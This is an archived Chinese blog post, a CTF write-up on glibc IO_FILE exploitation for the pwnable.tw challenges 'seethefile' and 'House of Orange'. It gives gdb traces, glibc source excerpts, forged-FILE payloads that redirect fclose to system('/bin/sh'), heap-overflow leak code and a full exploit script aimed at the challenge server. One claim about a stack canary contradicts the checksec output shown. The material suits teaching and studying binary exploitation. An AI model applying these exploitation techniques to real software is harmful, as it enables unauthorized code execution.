---
title: IO_FILE Pwn 利用整理 // Swings' Blog 浮生若梦
author: Swing
blog_name: Swings' Blog 浮生若梦
blog_url: https://bestwing.me/
source_url: https://bestwing.me/io-file-pwn.html
published_at: '2019-03-20'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags: []
summary: Know it then hack it!
license: 版权归原作者所有
content_hash: sha256:b7256d1b26b8afa3ae2c4f1afb53ca797418adcf9bcc8180d0fc8cda1812994c
---

> **原文标题**：IO_FILE Pwn 利用整理 // Swings' Blog 浮生若梦
> **作者 / 博客**：Swing（[Swings' Blog 浮生若梦](https://bestwing.me/)）
> **原文链接**：<https://bestwing.me/io-file-pwn.html>
> **发布日期**：2019-03-20 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

BEGIN_PAYLOAD20190321

0x01 seethefile

### 分析

程序主要有以下功能：

```c
switch ( atoi(&nptr) )
 {
   case 1:
     openfile();
     break;
   case 2:
     readfile();
     break;
   case 3:
     writefile();
     break;
   case 4:
     closefile();
     break;
   case 5:
     printf("Leave your name :");
     __isoc99_scanf("%s", &name);
     printf("Thank you %s ,see you next time\n", &name);
     if ( fp )
       fclose(fp);
     exit(0);
     return;
```

功能如其名，就不复述了，一些功能做了一点check。漏洞主要是两个

- nptr 栈溢出

​ `__isoc99_scanf("%s", &nptr);` 溢出发生在栈上

- name 溢出

​ `·__isoc99_scanf("%s", &name); // overflow in bss`

通过 checksec ，我们发现有canary ，栈溢出需要 bypass canary才能利用

```bash
[*] '/pwn/seethefile'
    Arch:     i386-32-little
    RELRO:    Partial RELRO
    Stack:    No canary found
    NX:       NX enabled
    PIE:      No PIE (0x8048000)
```

### 利用

当我们咋输入name的时候输入一段长的字符串的时候，在 fclose 会发生报错

```bash
Program received signal SIGSEGV, Segmentation fault.
[----------------------------------registers-----------------------------------]
EAX: 0x61616161 ('aaaa')
EBX: 0xf7fc9000 --> 0x1b1db0
ECX: 0xffffffff
EDX: 0xf7fca870 --> 0x0
ESI: 0x61616161 ('aaaa')
EDI: 0xf7fc9000 --> 0x1b1db0
EBP: 0xffffd6b8 --> 0xffffd708 --> 0x0
ESP: 0xffffd690 --> 0xf7fe77eb (<_dl_fixup+11>:	add    esi,0x15815)
EIP: 0xf7e749f7 (<_IO_new_fclose+23>:	cmp    BYTE PTR [esi+0x46],0x0)
EFLAGS: 0x10286 (carry PARITY adjust zero SIGN trap INTERRUPT direction overflow)
[-------------------------------------code-------------------------------------]
   0xf7e749eb <_IO_new_fclose+11>:	add    ebx,0x154615
   0xf7e749f1 <_IO_new_fclose+17>:	sub    esp,0x1c
   0xf7e749f4 <_IO_new_fclose+20>:	mov    esi,DWORD PTR [ebp+0x8]
=> 0xf7e749f7 <_IO_new_fclose+23>:	cmp    BYTE PTR [esi+0x46],0x0
   0xf7e749fb <_IO_new_fclose+27>:	jne    0xf7e74ba0 <_IO_new_fclose+448>
   0xf7e74a01 <_IO_new_fclose+33>:	mov    eax,DWORD PTR [esi]
   0xf7e74a03 <_IO_new_fclose+35>:	test   ah,0x20
   0xf7e74a06 <_IO_new_fclose+38>:	jne    0xf7e74b80 <_IO_new_fclose+416>
[------------------------------------stack-------------------------------------]
0000| 0xffffd690 --> 0xf7fe77eb (<_dl_fixup+11>:	add    esi,0x15815)
0004| 0xffffd694 --> 0x0
0008| 0xffffd698 --> 0xf7fc9000 --> 0x1b1db0
0012| 0xffffd69c --> 0xf7fc9000 --> 0x1b1db0
0016| 0xffffd6a0 --> 0xffffd708 --> 0x0
0020| 0xffffd6a4 --> 0xf7fee010 (<_dl_runtime_resolve+16>:	pop    edx)
0024| 0xffffd6a8 --> 0xf7e749eb (<_IO_new_fclose+11>:	add    ebx,0x154615)
0028| 0xffffd6ac --> 0x0
[------------------------------------------------------------------------------]
Legend: code, data, rodata, value
Stopped reason: SIGSEGV
_IO_new_fclose (fp=0x61616161) at iofclose.c:48
48	iofclose.c: No such file or directory.
```

我们会发现 fp 指针被覆盖成了_IO_new_fclose —> fp = 0x61616161

回顾下 fclose的知识点：

功能：关闭一个文件流，使用 fclose 就可以把缓冲区内最后剩余的数据输出到磁盘文件中，并释放文件指针和有关的缓冲区

```c
int
_IO_new_fclose (FILE *fp)
{
  int status;
  CHECK_FILE(fp, EOF);
#if SHLIB_COMPAT (libc, GLIBC_2_0, GLIBC_2_1)
  /* We desperately try to help programs which are using streams in a
     strange way and mix old and new functions.  Detect old streams
     here.  */
  if (_IO_vtable_offset (fp) != 0)
    return _IO_old_fclose (fp);
#endif
  /* First unlink the stream.  */
  if (fp->_flags & _IO_IS_FILEBUF)
    _IO_un_link ((struct _IO_FILE_plus *) fp);
  _IO_acquire_lock (fp);
  if (fp->_flags & _IO_IS_FILEBUF)
    status = _IO_file_close_it (fp);
  else
    status = fp->_flags & _IO_ERR_SEEN ? -1 : 0;
  _IO_release_lock (fp);
  _IO_FINISH (fp);
  if (fp->_mode > 0)
    {
      /* This stream has a wide orientation.  This means we have to free
         the conversion functions.  */
      struct _IO_codecvt *cc = fp->_codecvt;
      __libc_lock_lock (__gconv_lock);
      __gconv_release_step (cc->__cd_in.__cd.__steps);
      __gconv_release_step (cc->__cd_out.__cd.__steps);
      __libc_lock_unlock (__gconv_lock);
    }
  else
    {
      if (_IO_have_backup (fp))
        _IO_free_backup_area (fp);
    }
  if (fp != _IO_stdin && fp != _IO_stdout && fp != _IO_stderr)
    {
      fp->_flags = 0;
      free(fp);
    }
  return status;
}
versioned_symbol (libc, _IO_new_fclose, _IO_fclose, GLIBC_2_1);
strong_alias (_IO_new_fclose, __new_fclose)
versioned_symbol (libc, __new_fclose, fclose, GLIBC_2_1);
```

fclose 首先会调用_IO_unlink_it 将指定的 FILE 从_chain 链表中脱链

```c
if (fp->_flags & _IO_IS_FILEBUF)
  status = _IO_file_close_it (fp);
```

之后会调用_IO_file_close_it 函数，_IO_file_close_it 会调用系统接口 close 关闭文件

```c
if (fp->_IO_file_flags & _IO_IS_FILEBUF)
    status = _IO_file_close_it (fp);
```

最后调用 vtable 中的_IO_FINISH，其对应的是_IO_file_finish 函数，其中会调用 free 函数释放之前分配的 FILE 结构

```c
_IO_FINISH (fp);
```

根据调用流程，我们需要fake 一个io file ，所以首先，我们将 fp-> name buffer，因为这是我们可以控制的数据流。

[![img](./images/01.webp)](https://sw-blog.oss-cn-hongkong.aliyuncs.com/img/2024-02-28-1e7f7308e71144576ac01a57aba29c81-0cc709.png "img")

[![img](./images/02.webp)](https://sw-blog.oss-cn-hongkong.aliyuncs.com/img/2024-02-28-7f5bc134159fa9de3f62d26bfa1be167-f84fbf.png "img")

根据调试我们可以知道，我们需要构造的结构如下：

[![img](./images/03.webp)](https://sw-blog.oss-cn-hongkong.aliyuncs.com/img/2024-02-28-6f46dd1423c89ffd91bc0d878db255f5-4ba611.png "img")

记录下调试过程：

- 覆盖 *fp

  Payload 如下：

  ```python
  buffer = 0x804b260
  payload = ''
  payload += '/bin/sh\x00'.ljust(0x20,'\x00')+p32(buffer)

  payload = payload.ljust(0x94,"\x00")
  payload += p32(libc.symbols['system'])
  ```

  此时：

  ```bash
  [-------------------------------------code-------------------------------------]
     0xf7e749eb <_IO_new_fclose+11>:	add    ebx,0x154615
     0xf7e749f1 <_IO_new_fclose+17>:	sub    esp,0x1c
     0xf7e749f4 <_IO_new_fclose+20>:	mov    esi,DWORD PTR [ebp+0x8]
  => 0xf7e749f7 <_IO_new_fclose+23>:	cmp    BYTE PTR [esi+0x46],0x0
     0xf7e749fb <_IO_new_fclose+27>:	jne    0xf7e74ba0 <_IO_new_fclose+448>
     0xf7e74a01 <_IO_new_fclose+33>:	mov    eax,DWORD PTR [esi]
     0xf7e74a03 <_IO_new_fclose+35>:	test   ah,0x20
     0xf7e74a06 <_IO_new_fclose+38>:	jne    0xf7e74b80 <_IO_new_fclose+416>
  [------------------------------------stack-------------------------------------]
  0000| 0xffffd700 --> 0xf7fe77eb (<_dl_fixup+11>:	add    esi,0x15815)
  0004| 0xffffd704 --> 0x0
  0008| 0xffffd708 --> 0xf7fc9000 --> 0x1b1db0
  0012| 0xffffd70c --> 0xf7fc9000 --> 0x1b1db0
  0016| 0xffffd710 --> 0xffffd778 --> 0x0
  0020| 0xffffd714 --> 0xf7fee010 (<_dl_runtime_resolve+16>:	pop    edx)
  0024| 0xffffd718 --> 0xf7e749eb (<_IO_new_fclose+11>:	add    ebx,0x154615)
  0028| 0xffffd71c --> 0x0
  [------------------------------------------------------------------------------]
  Legend: code, data, rodata, value
  _IO_new_fclose (fp=0x804b260 <name>) at iofclose.c:48
  48	iofclose.c: No such file or directory.
  gdb-peda$ telescope $esi+0x46
  0000| 0x804b2a6 --> 0x0
  0004| 0x804b2aa --> 0x0
  0008| 0x804b2ae --> 0x0
  0012| 0x804b2b2 --> 0x0
  0016| 0x804b2b6 --> 0x0
  0020| 0x804b2ba --> 0x0
  0024| 0x804b2be --> 0x0
  0028| 0x804b2c2 --> 0x0
  ```

  `cmp BYTE PTR [esi+0x46],0x0` , 取[esi+0x46] 低位一byte的值，此时值为0，则 CMP 成立，不会跳转。

  ```bash
  [----------------------------------registers-----------------------------------]
  EAX: 0x6e69622f ('/bin')
  EBX: 0xf7fc9000 --> 0x1b1db0
  ECX: 0xffffffff
  EDX: 0x0
  ESI: 0x804b260 ("/bin/sh")
  EDI: 0xf7e16700 (0xf7e16700)
  EBP: 0xffffd728 --> 0xffffd778 --> 0x0
  ESP: 0xffffd700 --> 0xf7fe77eb (<_dl_fixup+11>:	add    esi,0x15815)
  EIP: 0xf7e74a24 (<_IO_new_fclose+68>:	cmp    edi,DWORD PTR [edx+0x8])
  EFLAGS: 0x10246 (carry PARITY adjust ZERO sign trap INTERRUPT direction overflow)
  [-------------------------------------code-------------------------------------]
     0xf7e74a14 <_IO_new_fclose+52>:	jne    0xf7e74aa8 <_IO_new_fclose+200>
     0xf7e74a1a <_IO_new_fclose+58>:	mov    edx,DWORD PTR [esi+0x48]
     0xf7e74a1d <_IO_new_fclose+61>:	mov    edi,DWORD PTR gs:0x8
  => 0xf7e74a24 <_IO_new_fclose+68>:	cmp    edi,DWORD PTR [edx+0x8]
     0xf7e74a27 <_IO_new_fclose+71>:	je     0xf7e74a4f <_IO_new_fclose+111>
     0xf7e74a29 <_IO_new_fclose+73>:	xor    eax,eax
     0xf7e74a2b <_IO_new_fclose+75>:	mov    ecx,0x1
     0xf7e74a30 <_IO_new_fclose+80>:	cmp    DWORD PTR gs:0xc,0x0
  ```

  紧接着，`cmp edi,DWORD PTR [edx+0x8]`在此处会发生报错，因为此时 edx 为 0 ，由上下文我们知道，

  `mov edx,DWORD PTR [esi+0x48]`, edx 由，[esi+0x48] 赋值，因此我们需要将[esi+0x48]设置成一个可读地址，esi 此时 fp 地址，所以我们修改 payload为如下

  ```python
  buffer = 0x804b260
  payload = ''
  payload += '/bin/sh\x00'.ljust(0x20,'\x00')+p32(buffer)

  payload = payload.ljust(0x48,'\x00')
  payload += p32(buffer+0x10)

  payload = payload.ljust(0x94,'\x00')
  payload += p32(libc.symbols['system'])
  ```

  因为后面有以下操作：

  ```bash
  [----------------------------------registers-----------------------------------]
  EAX: 0x6e69622f ('/bin')
  EBX: 0xf7fc9000 --> 0x1b1db0
  ECX: 0x1
  EDX: 0x804b270 --> 0x1
  ESI: 0x804b260 ("/bin/sh")
  EDI: 0xf7e16700 (0xf7e16700)
  EBP: 0xffffd728 --> 0xffffd778 --> 0x0
  ESP: 0xffffd700 --> 0xf7fe77eb (<_dl_fixup+11>:	add    esi,0x15815)
  EIP: 0xf7e74a53 (<_IO_new_fclose+115>:	mov    edx,eax)
  EFLAGS: 0x202 (carry parity adjust zero sign trap INTERRUPT direction overflow)
  [-------------------------------------code-------------------------------------]
     0xf7e74a4a <_IO_new_fclose+106>:	mov    eax,DWORD PTR [esi]
     0xf7e74a4c <_IO_new_fclose+108>:	mov    DWORD PTR [edx+0x8],edi
     0xf7e74a4f <_IO_new_fclose+111>:	add    DWORD PTR [edx+0x4],0x1
  => 0xf7e74a53 <_IO_new_fclose+115>:	mov    edx,eax
     0xf7e74a55 <_IO_new_fclose+117>:	and    edx,0x8000
     0xf7e74a5b <_IO_new_fclose+123>:	test   ah,0x20
     0xf7e74a5e <_IO_new_fclose+126>:	je     0xf7e74aa8 <_IO_new_fclose+200>
     0xf7e74a60 <_IO_new_fclose+128>:	sub    esp,0xc
  ```

  此时

  ```
  0xf7e74a4c <_IO_new_fclose+108>:	mov    DWORD PTR [edx+0x8],edi
  0xf7e74a4f <_IO_new_fclose+111>:	add    DWORD PTR [edx+0x4],0x1
  ```

  edx 为 fp+0x48 后的地址，此时如果也将 赋值为 buffer 地址，会修改掉 fp 的内容，所以我们随便往后偏移0x10
- 控制程序流程

  接着调试

  ```bash
  EAX: 0x804b260 ("/bin/sh")
  EBX: 0x804b260 ("/bin/sh")
  ECX: 0x0
  EDX: 0x0
  ESI: 0x0
  EDI: 0x0
  EBP: 0xffffd728 --> 0xffffd778 --> 0x0
  ESP: 0xffffd6e0 --> 0xf7fc9000 --> 0x1b1db0
  EIP: 0xf7e80910 (<_IO_new_file_close_it+256>:	movsx  eax,BYTE PTR [ebx+0x46])
  EFLAGS: 0x246 (carry PARITY adjust ZERO sign trap INTERRUPT direction overflow)
  [-------------------------------------code-------------------------------------]
     0xf7e8090c <_IO_new_file_close_it+252>:	pop    edi
     0xf7e8090d <_IO_new_file_close_it+253>:	ret
     0xf7e8090e <_IO_new_file_close_it+254>:	xchg   ax,ax
  => 0xf7e80910 <_IO_new_file_close_it+256>:	movsx  eax,BYTE PTR [ebx+0x46]
     0xf7e80914 <_IO_new_file_close_it+260>:	sub    esp,0xc
     0xf7e80917 <_IO_new_file_close_it+263>:	mov    eax,DWORD PTR [ebx+eax*1+0x94]
     0xf7e8091e <_IO_new_file_close_it+270>:	push   ebx
     0xf7e8091f <_IO_new_file_close_it+271>:	call   DWORD PTR [eax+0x44]
  ```

  我们此时跟到

  ```bash
  => 0xf7e80910 <_IO_new_file_close_it+256>:	movsx  eax,BYTE PTR [ebx+0x46]
     0xf7e80914 <_IO_new_file_close_it+260>:	sub    esp,0xc
     0xf7e80917 <_IO_new_file_close_it+263>:	mov    eax,DWORD PTR [ebx+eax*1+0x94]
     0xf7e8091e <_IO_new_file_close_it+270>:	push   ebx
     0xf7e8091f <_IO_new_file_close_it+271>:	call   DWORD PTR [eax+0x44]
  ```

  如果此时控制 eax ，我们则能控制程序流程，关键在于 ebx 和 eax 两个寄存器

  `movsx eax,BYTE PTR [ebx+0x46]` —> eax == 0

  `mov eax,DWORD PTR [ebx+eax*1+0x94]` —> eax = [ebx+0x94] ;ebx 此时为 fp 地址。

  则此时， eax = fp + 0x94

  我们要控制的跳转地址为 eax = [[fp+0x94]+0x44]

  所以我们设置如下payload

  ```python
  buffer = 0x804b260
  payload = ''
  payload += '/bin/sh\x00'.ljust(0x20,'\x00')+p32(buffer)

  payload = payload.ljust(0x48,'\x00')
  payload += p32(buffer+0x10)

  payload = payload.ljust(0x94,'\x00')
  payload += p32(0x804b2f8 - 0x44)

  payload = payload.ljust(0x94,'\x00')
  payload += p32(libc.symbols['system'])
  ```

  构造出来的file 结构如下：

  ```bash
  gdb-peda$ telescope 0x804b260 0x94
  0000| 0x804b260 ("/bin/sh")
  0004| 0x804b264 --> 0x68732f ('/sh')
  0008| 0x804b268 --> 0x0
  0012| 0x804b26c --> 0x0
  0016| 0x804b270 --> 0x0
  0020| 0x804b274 --> 0x0
  0024| 0x804b278 --> 0x0
  0028| 0x804b27c --> 0x0
  0032| 0x804b280 --> 0x804b260 ("/bin/sh")
  0036| 0x804b284 --> 0x0
  0040| 0x804b288 --> 0x0
  0044| 0x804b28c --> 0x0
  0048| 0x804b290 --> 0x0
  0052| 0x804b294 --> 0x0
  0056| 0x804b298 --> 0x0
  0060| 0x804b29c --> 0x0
  0064| 0x804b2a0 --> 0x0
  0068| 0x804b2a4 --> 0x0
  0072| 0x804b2a8 --> 0x804b270 --> 0x0
  0076| 0x804b2ac --> 0x0
  0080| 0x804b2b0 --> 0x0
  0084| 0x804b2b4 --> 0x0
  0088| 0x804b2b8 --> 0x0
  0092| 0x804b2bc --> 0x0
  0096| 0x804b2c0 --> 0x0
  --More--(25/148)
  0100| 0x804b2c4 --> 0x0
  0104| 0x804b2c8 --> 0x0
  0108| 0x804b2cc --> 0x0
  0112| 0x804b2d0 --> 0x0
  0116| 0x804b2d4 --> 0x0
  0120| 0x804b2d8 --> 0x0
  0124| 0x804b2dc --> 0x0
  0128| 0x804b2e0 --> 0x0
  0132| 0x804b2e4 --> 0x0
  0136| 0x804b2e8 --> 0x0
  0140| 0x804b2ec --> 0x0
  0144| 0x804b2f0 --> 0x0
  0148| 0x804b2f4 --> 0x804b2b4 --> 0x0
  0152| 0x804b2f8 --> 0xf7e51da0 (<__libc_system>:	sub    esp,0xc)
  0156| 0x804b2fc --> 0x0
  ```

  最后的 infoleak 只需要 读 `/proc/self/map` 即可

### exploit

```python
from swpwn import *

# context.terminal = ['python', '/pwn/notiterm.py', '-p', '15111', '-t', 'OSXTerminal', '-e']

# context.terminal = ['python', '/pwn/notiterm.py', '-p', '23333', '-t', 'terminal', '-e']

context.terminal = ['python', '/pwn/notiterm.py','-t', 'iterm', '-e']

io,elf,libc = init_pwn("./seethefile","libc_32.so.6",remote_detail = ("chall.pwnable.tw",10200),is_env = False)

  # 1. Open
  # 2. Read
  # 3. Write to screen
  # 4. Close
  # 5. Exit

def menu(idx):
    io.recvuntil(':')
    io.sendline(str(idx))

def leave_name(nm):
    menu(5)
    io.recvuntil(":")
    io.sendline(nm)

def read_file(nm):
    menu(1)
    io.recvuntil(":")
    io.sendline(nm)
    menu(2)
    menu(2)
    menu(3)

## -------- read remote libc ---------
# read_file('/proc/self/maps')
# libc_addr = io.recvuntil("r-xp")
# print(libc_addr)
# libc.address = int(libc_addr.split('-')[-3].split('\n')[1], 16)
# # log.info("\033[33m" + hex(libc.address) + "\033[0m")

# -------- set localhost libc --------

libc.address = 0xf7e17000
lg('libc addr:',libc.address)

gdb.attach(io,'''
    b _IO_new_fclose
    b *0xf7e74a60
    b *0xF7E80910
    b *0xF7E80917
    b *0xf7e74a24
    ''')

# ---- set fp ---> buffer addr -------
buffer = 0x804b260
payload = ''
payload += '/bin/sh\x00'.ljust(0x20,'\x00')+p32(buffer)

payload = payload.ljust(0x48,'\x00')
payload += p32(buffer+0x10)

payload = payload.ljust(0x94,'\x00')
payload += p32(0x804b2f8 - 0x44)

payload = payload.ljust(0x94,'\x00')
payload += p32(libc.symbols['system'])

# ---- fake fp ---> _lock pointer to 0 -----

# payload = payload.ljust(0x48,'\x00')
# payload += p32(buffer+0x10)

# payload = payload.ljust(0x94,'\x00')
# payload += p32(0x804b2f8 - 0x44)
# payload += p32(0xdeadbeef)

# payload += p32(libc.symbols['system'])

lg('system addr:',libc.symbols['system'])

pause()
leave_name(payload)
pause()

# lg("libc addr:",libc.address)

io.interactive()
```

## 0x02 houseoforange

这其实是一种，在没有 free 的情况下，构造 unsorted bin 进行 libc leak的方法。

### 原理

[https://code.woboq.org/userspace/glibc/malloc/malloc.c.html#4172](https://code.woboq.org/userspace/glibc/malloc/malloc.c.html#4173)

[![img](./images/04.webp)](https://sw-blog.oss-cn-hongkong.aliyuncs.com/img/2024-02-28-4128a667b72278b7487ad17e90278547-57b582.png "img")

当用户申请的 chunk， top chunk 不能满足的时候，有可能使用 sysmalloc 进行内存分配，当调用 sysmalloc 分配的时候，这里有两个选择

1. mmap
2. 扩展brk

[sysmalloc source code](https://code.woboq.org/userspace/glibc/malloc/malloc.c.html#2336)

从源码我们可以得知，如果得满足 `(*unsigned* *long*) (nb) >= (*unsigned* *long*) (mp_.mmap_threshold)` 不成立，则不会调用mmap

```c
if (av == NULL
      || ((unsigned long) (nb) >= (unsigned long) (mp_.mmap_threshold)
          && (mp_.n_mmaps < mp_.n_mmaps_max)))
    {
      char *mm;           /* return value from mmap call*/
    try_mmap:
```

当申请的 chunk 大小不大于 mmap 分配阈值，mmap_threshold`的值为`128*1024

扩展 brk top chunk 的时候还有两个assert 的存在

```c
assert ((old_top == initial_top (av) && old_size == 0) ||
        ((unsigned long) (old_size) >= MINSIZE &&
         prev_inuse (old_top) &&
         ((unsigned long) old_end & (pagesize - 1)) == 0));
/* Precondition: not enough current space to satisfy nb request */
assert ((unsigned long) (old_size) < (unsigned long) (nb + MINSIZE));
```

总结下就是：

1. old_size >= MINSIZE，即old_size不能太小
2. old_top 设置了 prev_inuse 标志位
3. old_end正好为页尾，即(&old_top+old_size)&(0x1000-1) == 0
4. old_size < nb+MINSIZE，old_size不够需求

当 top chunk 扩展完毕，旧的top chunk就会被free掉。

```c
if (old_size >= MINSIZE)
  {
    set_head (chunk_at_offset (old_top, old_size), (2 * SIZE_SZ) | PREV_INUSE);
    set_foot (chunk_at_offset (old_top, old_size), (2 * SIZE_SZ));
    set_head (old_top, old_size | PREV_INUSE | NON_MAIN_ARENA);
    _int_free (av, old_top, 1);
```

支持，如果我们能覆盖 top chunk，则可能伪造一个 unsorte bin ，进行info leak 。以及此处还有另外一个 trick

当我们申请一个largebin 的时候

```c
if (in_smallbin_range (size))
   {
     victim_index = smallbin_index (size);
     bck = bin_at (av, victim_index);
     fwd = bck->fd;
   }
 else
   {
     victim_index = largebin_index (size);
     bck = bin_at (av, victim_index);
     fwd = bck->fd;
     /* maintain large bins in sorted order */
     if (fwd != bck)
       {
         /* Or with inuse bit to speed comparisons */
         size |= PREV_INUSE;
         /* if smaller than smallest, bypass loop below */
         assert (chunk_main_arena (bck->bk));
         if ((unsigned long) (size)
             < (unsigned long) chunksize_nomask (bck->bk))
           {
             fwd = bck;
             bck = bck->bk;
             victim->fd_nextsize = fwd->fd;
             victim->bk_nextsize = fwd->fd->bk_nextsize;
             fwd->fd->bk_nextsize = victim->bk_nextsize->fd_nextsize = victim;
```

`malloc`源码中还把`old_top`的堆地址放到了堆里面，所以如果再次分配时候如果分配大小为`largebin`(也就是大于512字节)的`chunk`的话，就是可以既泄露`libc`又可以泄露`heap`。

### 分析

```c
int menu()
{
  puts("+++++++++++++++++++++++++++++++++++++");
  puts("@          House of Orange          @");
  puts("+++++++++++++++++++++++++++++++++++++");
  puts(" 1. Build the house                  ");
  puts(" 2. See the house                    ");
  puts(" 3. Upgrade the house                ");
  puts(" 4. Give up                          ");
  puts("+++++++++++++++++++++++++++++++++++++");
  return printf("Your choice : ");
}
```

主要四个核心功能，重点在 build 和upgrade

- build

  程序逻辑还比较清晰的，一共可以`build`四次，然后每次`build`的话就是3次堆分配，两次`malloc`，一次`calloc`，其中一次`malloc`是固定分配`0x10`字节作为控制堆块，里面存放着`name`和`color`的信息，另外按输入分配`name`的大小。

  [![img](./images/05.webp)](https://sw-blog.oss-cn-hongkong.aliyuncs.com/img/2024-02-28-31577117eac8c1f7b307fac7d526993a-51f0a9.png "img")
- upgrade

在`upgrade`函数中，修改`name`时候不顾实际`chunk`的堆大小是多少，直接进行编辑，最大可编辑`0x1000`大小，因而存在溢出。

[![img](./images/06.webp)](https://sw-blog.oss-cn-hongkong.aliyuncs.com/img/2024-02-28-524f4d9b37762df53ce512d909d094bb-e657f3.png "img")

由于没有 free ，所以这里我们采用上述原理的方法进行 free chunk to unsorte bin

### 利用

#### overwrite the top chunk

```python
build('0' * 8, 0x90, 1, 1)

pay = 'c' * 0x90
pay += p64(0) + p64(0x21)
pay += p32(0) + p32(0x20) + p64(0)
pay += p64(0) + p64(0xf21)
```

通过 堆溢出漏洞覆盖 top chunk，并构造好top chunk 的size 和 flag

```bash
gdb-peda$ heapinfo
(0x20)     fastbin[0]: 0x0
(0x30)     fastbin[1]: 0x0
(0x40)     fastbin[2]: 0x0
(0x50)     fastbin[3]: 0x0
(0x60)     fastbin[4]: 0x0
(0x70)     fastbin[5]: 0x0
(0x80)     fastbin[6]: 0x0
(0x90)     fastbin[7]: 0x0
(0xa0)     fastbin[8]: 0x0
(0xb0)     fastbin[9]: 0x0
                  top: 0x5555557580e0 (size : 0xf20)
       last_remainder: 0x0 (size : 0x0)
            unsortbin: 0x0
gdb-peda$ x/20gx 0x5555557580e0
0x5555557580e0:	0x0000000000000000	0x0000000000000f21
0x5555557580f0:	0x0000000000000000	0x0000000000000000
```

此时，构造 to chunk size 为 0xf21，满足条件，当申请大于 0xf21 size 的chunk 的时候，即可发生 free

#### trigger _int_free()

```python
upgrade(pay, len(pay), 1, 1)
```

执行payload 后

```bash
gdb-peda$ heapinfo
(0x20)     fastbin[0]: 0x0
(0x30)     fastbin[1]: 0x0
(0x40)     fastbin[2]: 0x0
(0x50)     fastbin[3]: 0x0
(0x60)     fastbin[4]: 0x0
(0x70)     fastbin[5]: 0x0
(0x80)     fastbin[6]: 0x0
(0x90)     fastbin[7]: 0x0
(0xa0)     fastbin[8]: 0x0
(0xb0)     fastbin[9]: 0x0
                  top: 0x55555577a010 (size : 0x20ff0)
       last_remainder: 0x555555758120 (size : 0xec0)
            unsortbin: 0x555555758120 (size : 0xec0)
gdb-peda$ parseheap
addr                prev                size                 status              fd                bk
0x555555758000      0x0                 0x20                 Used                None              None
0x555555758020      0x0                 0xa0                 Used                None              None
0x5555557580c0      0x0                 0x20                 Used                None              None
0x5555557580e0      0x0                 0x20                 Used                None              None
0x555555758100      0x0                 0x20                 Used                None              None
0x555555758120      0x0                 0xec0                Freed     0x2aaaab097b78    0x2aaaab097b78
```

此时 old top chunk 被放到了 unsortbin 里，此时我们也有了 main_arean 地址。

#### build a large chunk and info leak

```python
build('2', 0x400, 1, 1)

see()
io.recvuntil(": ")

libc_addr = myu64(io.recvn(6)) & ~(0x1000 - 1)
log.info("\033[33m" + hex(libc_addr) + "\033[0m")
libc.address = libc_addr - 0x3bd000
log.info("\033[33m" + hex(libc.address) + "\033[0m")

# leak heap with fd_nextsize, bk_nextsize
upgrade('2' * 0x10, 0x400, 1, 1)

see()
io.recvuntil("2" * 0x10)
heap_addr = myu64(io.recvn(6)) - 0x140
log.info("\033[33m" + hex(heap_addr) + "\033[0m")
```

当build 2 一个large bin 的时候 即 大于 512 字节的 chunk，为发生原理写的那个trick 得到heap地址

```bash
gdb-peda$ parseheap
addr                prev                size                 status              fd                bk
0x555555758000      0x0                 0x20                 Used                None              None
0x555555758020      0x0                 0xa0                 Used                None              None
0x5555557580c0      0x0                 0x20                 Used                None              None
0x5555557580e0      0x0                 0x20                 Used                None              None
0x555555758100      0x0                 0x20                 Used                None              None
0x555555758120      0x0                 0x20                 Used                None              None
0x555555758140      0x0                 0x410                Used                None              None
0x555555758550      0x0                 0x20                 Used                None              None
0x555555758570      0x0                 0xa70                Freed     0x2aaaab097b78    0x2aaaab097b78
0x555555758fe0      0xa70               0x10                 Used                None              None
0x555555758ff0      0x0                 0x10                 Freed                0x0               0x0
Corrupt ?! (size == 0) (0x555555759000)
gdb-peda$ mergeinfo 0x555555758140
==================================
            Merge info
==================================
The chunk will not merge with other
gdb-peda$ x/20gx 0x555555758140
0x555555758140:	0x0000000000000000	0x0000000000000411
0x555555758150:	0x00002aaaab090a32	0x00002aaaab098188
0x555555758160:	0x0000555555758140	0x0000555555758140
```

此时，我们也能得到了 libc 地址和heap地址。

#### File Stream Oriented Programming（FSOP）

紧接着，我们面临的另外一个问题就是如何控制程序流程。

我们知道，出现内存错误的时候一般会调用`malloc_printerr`，就像下面这样：

```
3547              if (__builtin_expect (fastbin_index (chunksize (victim)) != idx, 0))
3548                malloc_printerr ("malloc(): memory corruption (fast)");
```

接着跟进一下，发现调用了`__libc_message`，并且`action=do_abort`

```
5285    malloc_printerr (const char *str)
5286    {
5287      __libc_message (do_abort, "%s\n", str);
5288      __builtin_unreachable ();
5289    }
```

接着就是调用`abort`了：[链接](https://code.woboq.org/userspace/glibc/sysdeps/posix/libc_fatal.c.html#175)

```
175   if ((action & do_abort))
176     {
177       if ((action & do_backtrace))
178         BEFORE_ABORT (do_abort, written, fd);
179
180       /* Kill the application.  */
181       abort ();
182     }
```

接着就会调用`fflush`：[链接](https://code.woboq.org/userspace/glibc/stdlib/abort.c.html#abort)

```
70    /* Flush all streams.  We cannot close them now because the user
71       might have registered a handler for SIGABRT.  */
72    if (stage == 1)
73      {
74        ++stage;
75        fflush (NULL);
76      }
```

而`fflush`对应着下面这个函数：

```
5   #define fflush(s) _IO_flush_all_lockp (0)
```

这就是关键了：[链接](https://code.woboq.org/userspace/glibc/libio/genops.c.html#_IO_flush_all_lockp)

```c
_IO_flush_all_lockp (int do_lock)// 汇编abort + 248调用
{
  int result = 0;
  FILE *fp;
#ifdef _IO_MTSAFE_IO
  _IO_cleanup_region_start_noarg (flush_cleanup);
  _IO_lock_lock (list_all_lock);// 需要覆盖的地方
#endif
  for (fp = (FILE *) _IO_list_all; fp != NULL; fp = fp->_chain)
    {
      run_fp = fp;
      if (do_lock)
        _IO_flockfile (fp);
      if (((fp->_mode <= 0 && fp->_IO_write_ptr > fp->_IO_write_base)
           || (_IO_vtable_offset (fp) == 0
               && fp->_mode > 0 && (fp->_wide_data->_IO_write_ptr
                                    > fp->_wide_data->_IO_write_base))
           )
          && _IO_OVERFLOW (fp, EOF) == EOF)// 需要篡改为system的函数 汇编b *_IO_flush_all_lockp+356
        result = EOF;
      if (do_lock)
        _IO_funlockfile (fp);
      run_fp = NULL;
    }
#ifdef _IO_MTSAFE_IO
  _IO_lock_unlock (list_all_lock);
  _IO_cleanup_region_end (0);
#endif
  return result;
}
```

![image-20190305040412416](/Users/swing/Library/Application Support/typora-user-images/image-20190305040412416.png)

